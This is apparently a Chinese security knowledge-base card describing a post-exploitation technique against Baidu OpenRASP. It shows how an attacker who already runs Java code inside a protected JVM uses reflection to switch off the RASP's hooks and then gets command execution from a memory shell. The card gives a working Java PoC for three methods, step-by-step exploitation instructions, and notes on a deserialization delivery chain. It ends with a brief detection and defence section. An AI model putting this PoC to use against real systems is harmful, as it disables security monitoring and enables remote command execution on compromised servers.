---
id: web-java-rce-openrasp-disablehooks-reflection
title: 进程内反射关闭百度 OpenRASP：Config.disableHooks / hookWhiteAll+cloudSwitch / HookHandler.enableHook 三路卸防
type: scenario
domain: web
path: web/java/rce
technique: openrasp-config-disablehooks-reflection
tags:
- java
- rasp
- openrasp
- bypass
- reflection
- memshell
- post-exploitation
- command-execution
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1016
  verified_at: '2026-12-10T01:13:59+08:00'
  notes: 已对照原文与图03/04/05/14/15/16/17/18/19/20/23核对：doCheckWithoutRequest 的 getDisableHooks 放行与 cloudSwitch+hookWhiteAll 放行、Config.disableHooks/hookWhiteAll 字段、HookHandler enableHook 法三、卸防前后 whoami=root/id=uid=197609(shushu) 回显均与卡片一致；无 sources/作者/URL 残留，路径 web/java/rce 合法。dedup top 为卡自身，其余候选均不同链。未执行 PoC（未跑内存马）。
url: /docs/web/java/rce/web-java-rce-openrasp-disablehooks-reflection/
draft: false
kb_aliases:
- OpenRASP 卸载
- disableHooks
- hookWhiteAll cloudSwitch
- HookHandler enableHook
- RASP 后渗透
- 内存马卸防
---

## 一句话结论

在已被百度 OpenRASP 防护的 JVM 内拿到任意 Java 代码执行后，可以反射读取 `com.baidu.openrasp.config.Config` 单例并把 `disableHooks` 置为 true（或让 `cloudSwitch` 与 `hookWhiteAll` 同时为 true），或把 `com.baidu.openrasp.HookHandler` 的静态 final `AtomicBoolean enableHook` 改为 false；此后每次 hook 检测在 `doCheckWithoutRequest` 入口即 return，`Runtime.exec`/`ProcessBuilder` 不再被拦截，内存马的命令执行与回显随之生效。

## 原理

- **OpenRASP 的拦截位置**：Java 侧通过 `-javaagent` 的 `premain` 注入 `ClassFileTransformer`，对 `ProcessImpl` 等敏感类插桩；每次 hook 检测前先执行 `doCheckWithoutRequest`，其开头是放行判断（截图实证）：
  - `if (Config.getConfig().getDisableHooks()) return;` —— 单一开关即可跳过所有检测；
  - `if (Config.getConfig().getCloudSwitch() && Config.getConfig().getHookWhiteAll()) return;` —— 云端开关与"全部走白名单"同时为真也直接放行。
- **Config 是进程内单例**：`Config.getConfig()` 返回静态实例，`disableHooks`、`hookWhiteAll`、`cloudSwitch` 均为普通私有字段（反编译 `rasp-engine.jar` 可见）。拿到代码执行的攻击者用反射 `setAccessible(true)` 即可改写这两个字段，等于从进程内部关掉了自己的监控。
- **类的可见性**：OpenRASP 类通常由 agent/系统类加载器加载，但业务线程的上下文类加载器往往能解析到（文章用 `Thread.currentThread().getContextClassLoader().loadClass("com.baidu.openrasp.config.Config")`），失败时还可遍历已加载类或改用加载 HookHandler 的 ClassLoader。
- **第三路：关总开关**：`com.baidu.openrasp.HookHandler` 中 `enableHook` 是 `static final AtomicBoolean`；反射修改 static final 字段需要先通过 `Field.modifiers` 去掉 `final` 位再 `set(new AtomicBoolean(false))`，之后所有 hook 检查短路。
- **为什么需要卸防**：文章环境中，通过 Commons Collections 反序列化投递的内存马能注册 `/shell` 并正常响应（响应头 `X-Powered-By: OpenRASP`），但 `cmd=` 命令只返回固定文案、不执行——说明 RASP 只拦了命令执行 sink；卸掉开关后同一条内存马立即能执行 `whoami`/`id` 并回显。

## 触发条件

- 目标 JVM 以 `-javaagent` 加载了百度 OpenRASP（响应头常见 `X-Powered-By: OpenRASP`，或存在 `com.baidu.openrasp.*` 类）。
- 攻击者已获得任意 Java 代码执行（反序列化链、内存马、表达式注入、JSP webshell 等），且该代码能访问 OpenRASP 的配置类。
- OpenRASP 未对配置字段做防反射加固（未隔离类加载器/模块，未校验 `disableHooks` 写入）。
- 若目标 RASP 实现不同（非百度 OpenRASP），字段名与开关路径需按其 agent jar 重新定位。

## 利用步骤

1. 通过反序列化（如 Commons Collections + TemplatesImpl）投递内存马并确认可访问、可回显页面。
2. 用内存马执行 `whoami` 等命令，观察是否被 RASP 拦截（响应正常但没有命令输出）。
3. 在内存马方法中插入卸防代码（任选法一/二/三），反射改写 OpenRASP 配置或 HookHandler 开关。
4. 再次请求执行命令，确认输出正常（文章最终 `id` 返回 `uid=197609(shushu) ...`，`whoami` 返回 `root`）。
5. 若回显受限，可退化为"命令输出重定向到文件 + 内存马读文件"两步：`cmd /c dir > ./result` 后读取 `./result`（文章在 Windows 下演示）。

## PoC

```java
// 法一：disableHooks 一键放行
Class<?> clz = Thread.currentThread().getContextClassLoader()
        .loadClass("com.baidu.openrasp.config.Config");
Object ins = clz.getDeclaredMethod("getConfig").invoke(null);
java.lang.reflect.Field disableHooks = clz.getDeclaredField("disableHooks");
disableHooks.setAccessible(true);
disableHooks.set(ins, true);

// 法二：hookWhiteAll + cloudSwitch 同时为 true
java.lang.reflect.Field hookWhiteAll = clz.getDeclaredField("hookWhiteAll");
hookWhiteAll.setAccessible(true);
hookWhiteAll.set(ins, true);
java.lang.reflect.Field cloudSwitch = clz.getDeclaredField("cloudSwitch");
cloudSwitch.setAccessible(true);
cloudSwitch.set(ins, true);

// 法三：HookHandler.enableHook 静态 final AtomicBoolean 改为 false
Object o = Class.forName("com.baidu.openrasp.HookHandler").newInstance();
java.lang.reflect.Field f = o.getClass().getDeclaredField("enableHook");
java.lang.reflect.Field m = java.lang.reflect.Field.class.getDeclaredField("modifiers");
m.setAccessible(true);
m.setInt(f, f.getModifiers() & ~java.lang.reflect.Modifier.FINAL);
f.set(o, new java.util.concurrent.atomic.AtomicBoolean(false));
```

## 变体与关联

- **不做配置篡改的绕过**：新线程执行命令（RASP 按 HTTP 线程上下文/调用栈判断，见 [[web-java-rce-rasp-http-thread-context-new-thread-bypass]]）；反射调用 `ProcessImpl.create` 直接建进程（[[web-java-rce-processimpl-constructor-reflect-exec]]）；`Unsafe.allocateInstance(UNIXProcess/ProcessImpl)` + `forkAndExec` 绕构造器 hook（[[web-java-rce-unsafe-allocateinstance-unixprocess-forkandexec]]）。
- **投递链**：文章用 Commons Collections 3.2.1 的 `Hashtable + DefaultedMap + FactoryTransformer/InstantiateFactory + TrAXFilter + TemplatesImpl` 链加载内存马，该链已有卡片 [[web-java-deser-commonscollections-321-hashtable-fasthashmap-defaultedmap-traxfilter]]；内存马的 `RequestMappingHandlerMapping#registerMapping` 动态注册方式见 [[web-java-deser-fastjson-1247-templatesimpl-springcontroller-memshell]]。
- **其他 RASP**：商业/开源 RASP 的开关字段各不相同（agent 配置类、hook 总开关、规则开关），通用思路是反编译 agent jar 找到"检测前放行"条件，再从进程内改写其状态。

## 检测与防御

- **RASP 自身加固**：把配置与开关放进应用类加载器不可见的隔离模块（JDK 9+ 用模块封装限制反射），对 `disableHooks` 等字段的写入做完整性校验或二次确认；定期自检开关状态。
- **检测信号**：进程内出现对 `com.baidu.openrasp.*` 类的反射访问/字段写入；OpenRASP 日志中 `doCheckWithoutRequest` 大面积直接放行；响应头仍有 `X-Powered-By: OpenRASP` 但同一接口命令执行成功。
- **配套**：及时清除内存马（参考 `defense/detection` 下的 Spring MVC mapping registry、Tomcat Filter 内存马排查卡片），升级 OpenRASP 并限制业务代码与 agent 类的可见性。
